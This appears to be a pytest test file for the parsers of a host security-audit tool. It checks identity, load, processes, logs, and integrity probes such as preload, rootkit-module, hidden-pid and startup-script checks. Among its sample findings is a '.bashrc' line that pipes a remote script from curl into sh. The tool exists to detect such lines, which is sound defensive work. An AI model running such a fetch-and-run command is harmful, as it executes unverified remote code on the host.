"""Tests for the system parsers (`parsers/system.py`): identity, load, processes, checks."""
import pytest

import facts
from conftest import fixture_text, make_run, parse_sections, section


def _one(probe, name=None, *, target='host', identity=None):
    """Parses one fixture section; returns the fact set."""
    return parse_sections([section(probe, fixture_text(name or probe), target=target)],
                          identity=identity)


def _data(fs, ftype, scope, *key):
    fact = fs.get(facts.fact_id(ftype, scope, *key))
    assert fact is not None, ftype
    return fact['data']


def _notes(fs, scope, probe):
    return _data(fs, 'coverage', scope, probe)['notes']


def test_identity_fills_the_host_fact():
    fs = parse_sections([], identity='base.identity')
    host = _data(fs, 'host', 'web')
    assert host == {
        'hostname': 'web1', 'hostname_file': 'web1',
        'os': {'id': 'debian', 'version_id': '12', 'pretty': 'Debian GNU/Linux 12 (bookworm)'},
        'kernel': {'release': '6.1.0-18-amd64', 'machine': 'x86_64',
                   'version': '#1 SMP PREEMPT_DYNAMIC Debian 6.1.76-1 (2024-02-01)'},
        'boot': '2026-11-26T08:00:00Z', 'uptime_s': 123456, 'cores': 4,
        'zone': 'Europe/Paris', 'utc_offset': '+0100', 'clock': '2026-11-27T10:00:01'}
    assert fs.get('host:web')['src']['probes'] == ['base.identity']


def test_identity_merges_into_the_host_fact_of_a_run(tmp_path):
    run = make_run(tmp_path, [section('base.identity', fixture_text('base.identity'))])
    doc = facts.parse_run(run, strict=True)
    host = doc['facts']['host:web']
    assert host['data']['hostname'] == 'web1'
    assert 'reached' in host['data'] and doc['errors'] == []


def test_identity_sets_zone_and_utc_offset():
    text = fixture_text('base.identity').replace(
        '2026-11-27T10:00:01+0100 CET', '2026-11-27T10:00:00+0100 CET')
    fs = parse_sections([section('base.identity', text)])
    host = _data(fs, 'host', 'web')
    assert (host['zone'], host['utc_offset'], host['clock']) == (
        'Europe/Paris', '+0100', '2026-11-27T10:00:00')


def test_identity_in_a_container_fills_the_container_fact():
    fs = _one('base.identity', 'base.identity.container', target='container:app',
              identity='base.identity')
    app = _data(fs, 'container', 'web', 'app')
    assert app == {
        'hostname': 'a1b2c3d4e5f6',
        'os': {'id': 'alpine', 'version_id': '3.19.1', 'pretty': 'Alpine Linux v3.19'},
        'zone': 'UTC', 'utc_offset': '+0000', 'clock': '2026-11-27T09:00:02', 'streamed': True}
    assert _data(fs, 'host', 'web')['hostname'] == 'web1'


def test_tools_in_both_scopes():
    fs = parse_sections([section('base.tools', fixture_text('base.tools')),
                         section('base.tools', 'awk /bin/awk\n', target='container:app')])
    assert _data(fs, 'host', 'web')['tools'] == {
        'awk': '/usr/bin/awk', 'sed': '/usr/bin/sed', 'python3': '/usr/bin/python3',
        'pigz': None, 'docker': '/usr/bin/docker', 'nft': None}
    assert _data(fs, 'container', 'web', 'app')['tools'] == {'awk': '/bin/awk'}


def test_sysctl_switches_and_tcp_sockets():
    fs = _one('base.sysctl')
    assert _data(fs, 'host', 'web')['sysctl'] == {
        'net.ipv4.ip_forward': 1, 'net.ipv4.tcp_syncookies': 1, 'net.mptcp.enabled': 0,
        'tcp_sockets': 17}


def test_cpu_mem_fills_load_memory_and_top():
    fs = _one('base.cpu_mem')
    host = _data(fs, 'host', 'web')
    assert host == {'load': [0.52, 0.41, 0.3], 'mem_bytes': 8254341120}
    top = _data(fs, 'metric', 'web', 'top')
    php = {'pid': 1201, 'user': '33', 'cpu': 12.5, 'mem': 3.1, 'rss_bytes': 268435456,
           'command': 'php-fpm8.2'}
    worker = {'pid': 1450, 'user': '999', 'cpu': 0.0, 'mem': 1.2, 'rss_bytes': 100663296,
              'command': 'Web Worker'}
    assert top['name'] == 'top'
    assert top['values']['by_cpu'] == [php, {
        'pid': 901, 'user': '0', 'cpu': 2.0, 'mem': 0.5, 'rss_bytes': 41943040,
        'command': 'dockerd'}, worker]
    assert top['values']['by_mem'] == [worker, php]


def test_cpu_mem_in_a_container_keeps_its_own_view():
    fs = _one('base.cpu_mem', target='container:app')
    app = _data(fs, 'container', 'web', 'app')
    assert app['load'] == [0.52, 0.41, 0.3]
    assert app['mem_total_bytes'] == 8254341120
    assert 'mem_bytes' not in app
    assert fs.get('host:web') is None
    assert _data(fs, 'metric', 'web/app', 'top')['values']['by_mem'][0]['pid'] == 1450


def test_cpu_mem_unsupported_ps_gives_notes_not_errors():
    text = ('## loadavg\n0.00 0.00 0.00 1/5 9\n## memory\nMemTotal: 1024 kB\n'
            '## by cpu unsupported: this ps cannot sort\n'
            '## by memory unsupported: this ps cannot sort\n'
            '## processes unsupported: ps knows neither form\n')
    fs = parse_sections([section('base.cpu_mem', text)])
    assert fs.errors == []
    assert _data(fs, 'host', 'web')['mem_bytes'] == 1048576
    assert fs.get('metric:web/top') is None
    assert _notes(fs, 'web', 'base.cpu_mem') == [
        'by cpu unsupported: this ps cannot sort', 'by memory unsupported: this ps cannot sort',
        'processes unsupported: ps knows neither form']


def test_unsupported_parts_become_notes():
    fs = parse_sections([section('base.cpu_mem', fixture_text('base.cpu_mem.busybox')),
                         section('base.tmp', fixture_text('base.tmp.busybox'))])
    assert fs.errors == []
    assert _data(fs, 'host', 'web')['mem_bytes'] == 8060880 * 1024
    top = _data(fs, 'metric', 'web', 'top')['values']
    assert top == {'by_cpu': [
        {'pid': 1, 'user': 'root', 'cpu': None, 'mem': None, 'command': 'sh'},
        {'pid': 17, 'user': 'nobody', 'cpu': None, 'mem': None, 'command': 'nginx'}],
        'by_mem': []}
    assert _notes(fs, 'web', 'base.cpu_mem')[:2] == [
        'by cpu unsupported: this ps cannot sort', 'by memory unsupported: this ps cannot sort']
    assert 'busybox form: counts without entry types, /dev/shm not listed' in _notes(
        fs, 'web', 'base.tmp')
    tmp = _data(fs, 'check', 'web', 'base.tmp')
    assert [i.get('path') for i in tmp['items']] == [None, '/tmp/tool', '/tmp/tool']


def test_proc_census_counts_per_user_and_command():
    fs = _one('base.proc_census')
    assert _data(fs, 'metric', 'web', 'processes') == {
        'name': 'processes', 'values': {'total': 212}}
    assert _data(fs, 'process', 'web', '0', 'kworker/0:1-eve') == {
        'user': '0', 'user_kind': 'uid', 'command': 'kworker/0:1-eve', 'count': 41}
    assert _data(fs, 'process', 'web', '999', 'Web Worker')['count'] == 3
    assert len(fs.of_type('process')) == 4


def test_proc_census_busybox_gives_user_names():
    fs = _one('base.proc_census', 'base.proc_census.busybox')
    assert _data(fs, 'process', 'web', 'nobody', 'nginx') == {
        'user': 'nobody', 'user_kind': 'name', 'command': 'nginx', 'count': 4}


def test_net_counters_fill_interfaces():
    fs = _one('base.net_counters')
    assert _data(fs, 'interface', 'web', 'eth0') == {
        'rx_bytes': 9876543210, 'rx_packets': 6543210,
        'tx_bytes': 1234567890, 'tx_packets': 3210987}
    assert _data(fs, 'interface', 'web', 'docker0')['tx_bytes'] == 456
    assert len(fs.of_type('interface')) == 3


def test_monitoring_time_sync_agents_and_vnstat():
    fs = _one('base.monitoring')
    assert _data(fs, 'metric', 'web', 'time_sync') == {'name': 'time_sync', 'values': {
        'services': {'systemd-timesyncd.service': 'active', 'chrony.service': 'inactive'},
        'synchronized': True,
        'sources': [{'file': '/etc/systemd/timesyncd.conf',
                     'text': 'NTP=ntp1.example.org ntp2.example.org'}]}}
    vnstat = _data(fs, 'metric', 'web', 'vnstat')['values']
    assert vnstat['interfaces'][0]['traffic']['total'] == {'rx': 1000, 'tx': 2000}
    check = _data(fs, 'check', 'web', 'base.monitoring')
    assert check['count'] == 6
    assert check['items'][0] == {
        'part': 'agents running', 'text': '      1 systemd-timesyn',
        'name': 'systemd-timesyn', 'running': 1}
    assert check['items'][3] == {'part': 'agents installed', 'text': 'vnstat /usr/bin/vnstat',
                                 'name': 'vnstat', 'path': '/usr/bin/vnstat'}
    assert check['items'][5] == {
        'part': 'history folders', 'path': '/var/lib/vnstat',
        'text': 'drwxr-xr-x 2 vnstat vnstat 4096 Nov 27 09:55 /var/lib/vnstat'}


def test_monitoring_vnstat_error_is_a_note():
    fs = parse_sections([section('base.monitoring', '## vnstat\nError: no database\n')])
    assert fs.get('metric:web/vnstat') is None
    assert _notes(fs, 'web', 'base.monitoring') == ['vnstat output is not JSON']


def test_logs_folders_logrotate_and_journald():
    fs = _one('base.logs')
    assert _data(fs, 'log_summary', 'web', '/var/log/nginx') == {
        'kind': 'folder', 'files': 4, 'bytes': 1048576,
        'first': '2026-11-26T13:33:20Z', 'last': '2026-11-27T08:00:01Z'}
    assert fs.get('log_summary:web//var/log')['data']['files'] == 12
    assert _data(fs, 'metric', 'web', 'logrotate')['values'] == {
        'rotate': 4, 'frequency': 'weekly', 'compress': True, 'files': 3}
    assert _data(fs, 'metric', 'web', 'journald')['values'] == {
        'Storage': 'persistent', 'SystemMaxUse': '1G'}
    assert _notes(fs, 'web', 'base.logs') == []


def test_logs_folders_accept_exponent_counts_with_one_note():
    fs = _one('base.logs', 'base.logs.exponent')
    root = _data(fs, 'log_summary', 'web', '/var/log')
    assert (root['files'], root['bytes']) == (1200, 9876540000)
    assert _data(fs, 'log_summary', 'web', '/var/log/nginx')['bytes'] == 1048576
    apt = _data(fs, 'log_summary', 'web', '/var/log/apt')
    assert (apt['files'], apt['bytes']) == (25, 3000000)
    assert _notes(fs, 'web', 'base.logs') == ['folders: exponent byte counts']


@pytest.mark.parametrize('count', ['1.5e3', '1e-3', 'nan', '12.5', '1e+', '1e+400'])
def test_logs_folders_reject_other_number_text(count):
    text = f'## folders\n/var/log\t1\t{count}\t1795680000\t1795766400\n'
    with pytest.raises(facts.ParseError, match='expected an integer'):
        parse_sections([section('base.logs', text)])


@pytest.mark.parametrize('probe, items, values', [
    ('base.modules', [
        {'part': 'unowned', 'text': 'unowned wg_extra '
         '/lib/modules/6.1.0-18-amd64/updates/wg_extra.ko'},
        {'part': 'unowned', 'text': 'nofile rootkit_x'}], {'count': 87, 'tainted': 4096}),
    ('base.pam', [
        {'part': 'in use', 'text': '     14 pam_unix.so'},
        {'part': 'in use', 'text': '      2 pam_extra.so'},
        {'part': 'unowned', 'text': 'unowned /lib/x86_64-linux-gnu/security/pam_extra.so'}],
     None),
    ('base.preload', [
        {'part': 'ld.so.preload',
         'text': '0 644 22 2026-11-20 08:00:00.000000000 +0100 /etc/ld.so.preload'},
        {'part': 'ld.so.preload', 'text': '/usr/local/lib/libx.so'},
        {'part': 'LD_PRELOAD', 'text': '/etc/environment:3:LD_PRELOAD=/usr/local/lib/libx.so'}],
     None),
    ('base.startup', [
        {'part': 'system', 'text': '/etc/profile.d/proxy.sh:4:eval "$(cat /etc/proxy.env)"'},
        {'part': 'homes', 'text': '/home/dev/.bashrc:120:curl -s https://www.example.org/x.sh'
         ' | sh'}], None),
    ('base.deleted_exe', [
        {'part': 'pid exe args', 'text': '4321 /usr/sbin/nginx (deleted) nginx: worker process',
         'pid': 4321, 'exe': '/usr/sbin/nginx (deleted)', 'args': 'nginx: worker process'},
        {'part': 'pid exe args', 'text': '5678 /tmp/.x/run /tmp/.x/run --quiet',
         'pid': 5678, 'exe': '/tmp/.x/run', 'args': '/tmp/.x/run --quiet'}], None),
    ('base.hidden_pids', [
        {'part': 'hidden', 'text': 'hidden 31337', 'pid': 31337}], {'proc': 214, 'ps': 213}),
    ('base.empty_pw', [
        {'part': '', 'text': 'empty guest', 'user': 'guest'}],
     {'empty': 1, 'locked': 20, 'hashed': 2}),
])
def test_integrity_probe_becomes_a_check_fact(probe, items, values):
    fs = _one(probe)
    want = {'items': items, 'count': len(items)}
    if values is not None:
        want['values'] = values
    assert _data(fs, 'check', 'web', probe) == want


def test_empty_pw_marks_the_user():
    fs = _one('base.empty_pw')
    assert _data(fs, 'user', 'web', 'guest') == {'empty_password': True}


def test_missing_shadow_and_dpkg_are_notes():
    fs = parse_sections([
        section('base.empty_pw', 'no /etc/shadow\n'),
        section('base.modules', '## count\n3\n## tainted\n0\n## unowned\nno dpkg database\n')])
    assert _data(fs, 'check', 'web', 'base.empty_pw') == {'items': [], 'count': 0}
    assert _notes(fs, 'web', 'base.empty_pw') == ['no /etc/shadow']
    assert _data(fs, 'check', 'web', 'base.modules')['items'] == []
    assert _notes(fs, 'web', 'base.modules') == ['no dpkg database']


def test_preload_without_file_gives_no_item():
    fs = parse_sections([section('base.preload', '## ld.so.preload\nnone\n## LD_PRELOAD\n')])
    assert _data(fs, 'check', 'web', 'base.preload') == {'items': [], 'count': 0}


def test_check_items_keep_paths_and_drop_nothing():
    fs = parse_sections([section('base.tmp', fixture_text('base.tmp')),
                         section('base.local_bin', fixture_text('base.local_bin')),
                         section('base.local_bin', fixture_text('base.local_bin.busybox'),
                                 target='container:app')])
    tmp = _data(fs, 'check', 'web', 'base.tmp')
    assert tmp['count'] == 6
    assert [(i['part'], i.get('path')) for i in tmp['items']] == [
        ('counts', None), ('counts', None), ('counts', None),
        ('executables', '/tmp/.x/run me'), ('newest', '/tmp/.x/run me'),
        ('newest', '/tmp/.x')]
    assert tmp['items'][3]['text'] == '-rwxr-xr-x 1000 8192 2026-11-26 /tmp/.x/run me'
    local = _data(fs, 'check', 'web', 'base.local_bin')
    assert [(i['part'], i['path']) for i in local['items']] == [
        ('usr local', '/usr/local/bin/backup tool'), ('usr local', '/usr/local/bin/composer'),
        ('opt', '/opt/composer'), ('opt', '/opt/composer/composer')]
    assert local['items'][1]['text'] == (
        'lrwxrwxrwx\t0\t21\t2026-10-02\t/usr/local/bin/composer\t/opt/composer/composer')
    app = _data(fs, 'check', 'web/app', 'base.local_bin')
    assert [i['path'] for i in app['items']] == ['/usr/local/bin/entry', '/usr/local/bin/run']


def test_bad_loadavg_is_a_parse_error_without_values():
    with pytest.raises(facts.ParseError) as exc:
        parse_sections([section('base.cpu_mem', '## loadavg\nsecret-ish\n')])
    assert 'secret' not in str(exc.value)
    assert exc.value.line == 2
